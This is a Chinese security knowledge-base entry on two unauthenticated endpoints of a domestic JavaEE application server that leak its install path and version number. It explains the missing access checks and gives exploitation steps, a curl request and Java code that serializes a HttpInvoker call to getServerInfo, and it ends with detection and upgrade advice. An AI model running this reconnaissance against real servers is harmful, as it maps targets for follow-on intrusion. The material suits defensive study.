---
id: web-java-component-appserver-notinrealm-location-serverinfo-disclosure
title: 某国产商用 JavaEE 应用服务器未授权信息泄露：/console/notinrealm/rest/commons/location 返回安装路径，HttpInvoker commonCall getServerInfo 返回版本号
type: scenario
domain: web
path: web/java/component
technique: notinrealm-location-serverinfo-disclosure
tags:
- java
- javaee
- middleware
- info-disclosure
- recon
- unauthorized
- version-leak
- path-leak
cve: []
severity: low
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
affected_versions: 7.0.4.3、7.0.4.9 可用；7.0.4.9_M9 已失效（原文小技巧说明，中间版本未知）
verification:
  verified_by: verifier-V1550
  verified_at: '2026-12-25T20:48:11+08:00'
  notes: 已对照原文核对：location 接口与 commonCall getServerInfo 的免鉴权链路一致；适用版本为原文明确表述（7.0.4.3、7.0.4.9 可用，7.0.4.9_M9 失效，中间版本未知），affected_versions 按原文保留。
url: /docs/web/java/component/web-java-component-appserver-notinrealm-location-serverinfo-disclosure/
draft: false
kb_aliases:
- notinrealm rest commons location
- commons/location 安装路径
- getServerInfo
- 中间件安装路径泄露
- 中间件版本泄露
- 版本号接口泄露
---

## 一句话结论

该中间件 console 的 `/console/notinrealm/rest/commons/location` 位于 `none-realm-resources`（无 `auth-constraint`）且 `AuthorityFilter` 对未登记权限的 URL 直接放行，未登录 GET 即返回中间件安装路径；另可经未授权 `/console/service` 的 HttpInvoker `commoncall` 反射调用 `InvokedCommonBean#getServerInfo` 返回版本号。两者在 7.0.4.3、7.0.4.9 可用，7.0.4.9_M9 已失效。

## 原理

- **`commons/location` 免鉴权**：`/notinrealm/rest/*` 与 `/service`、`/dwr/**` 同在 `web.xml` 的 `none-realm-resources` 资源集（无 `auth-constraint`）；`AuthorityFilter#hasAuthorityUrl` 对 `urlsMap` 未命中的路径（`twoptions.properties` 只登记 `/rest/home` 等 REST 权限项）直接返回 true。`GET /console/notinrealm/rest/commons/location` 返回安装路径（原文截图给出安装目录）。
- **`getServerInfo` 免鉴权**：`/console/service` HttpInvoker 未授权（同上），`methodType=commoncall` 走 `Router.routeToPOJOMethod` → `ReflectMethodInvoker` 反射调用 `com.tongweb.heimdall.common.util.InvokedCommonBean` 的 public 方法；`methodName=getServerInfo` 返回服务端信息（含版本）。
- **版本适用性**：原文"其他小技巧"注明该接口"只能在老版本用，目前确定 7.0.4.9_M9 中失效，7.0.4.9、7.0.4.3 可用，中间版本未知"；`getServerInfo` 标注"适用版本同上"。

## 触发条件

- 9060 系统端口可达，console 应用默认存在。
- 版本 7.0.4.3 或 7.0.4.9（7.0.4.9_M9 已失效）。
- `getServerInfo` 依赖未加 token 鉴权的 `/console/service` HttpInvoker。

## 利用步骤

1. `GET http://<host>:9060/console/notinrealm/rest/commons/location` → 返回中间件安装路径。
2. 构造 `RemoteInvocation`：外层 `method="call"`、`paramTypes=[com.tongweb.common.remotecall.RemoteInvocation]`、`args=[inner]`；inner `targetBean="COMMONBEAN"`、`methodType=commoncall`、`methodName="getServerInfo"`、`arguments=[]`；序列化后 POST `/console/service` → 返回版本信息。
3. 用安装路径定位 Web 目录/日志/`autodeploy` 等位置，用版本号选择对应漏洞。

## PoC

```bash
curl -s http://<host>:9060/console/notinrealm/rest/commons/location
```

```java
// getServerInfo（原文 getVersion 方法）
com.tongweb.common.remotecall.RemoteInvocation inner = new com.tongweb.common.remotecall.RemoteInvocation();
inner.setTargetBean("COMMONBEAN");
inner.setMethodType(MethodType.commoncall);
inner.setMethodName("getServerInfo");
inner.setArguments(new Object[]{});

RemoteInvocation outer = new RemoteInvocation("call",
        new Class[]{Class.forName("com.tongweb.common.remotecall.RemoteInvocation")},
        new Object[]{inner});
ByteArrayOutputStream baos = new ByteArrayOutputStream();
try (ObjectOutputStream oos = new ObjectOutputStream(baos)) { oos.writeObject(outer); }
// POST 序列化 body 到 http://<host>:9060/console/service
```

## 变体与关联

- **同入口其它 sink**：`commoncall` 的 `checkJndi`/`checkBasic`（见 [[web-java-component-appserver-httpinvoker-commoncall-checkjndi-ldaps-jndi]]）、MBean 路线改 accesslog/部署（见 [[web-java-component-appserver-httpinvoker-mbean-accesslog-jsp-webshell]]、[[web-java-component-appserver-httpinvoker-deployer-mbean-autodeploy-directory]]）。
- **用途**：安装路径是日志/autodeploy/Web 目录定位的前置；版本号用于匹配已知漏洞。
- **边界**：7.0.4.9_M9 已修复 location 接口；`getServerInfo` 依赖 `/service` 匿名可用（同版本线修复）。

## 检测与防御

- 检测：`/console/notinrealm/rest/commons/location` 访问日志；`/console/service` 序列化流中含 `getServerInfo`；未授权来源访问 9060。
- 防御：升级到 7.0.4.9_M9 及以上；限制 9060 来源；给 `/notinrealm/*` 与 `/service` 加鉴权/权限项；关闭版本/路径等多余信息回显。
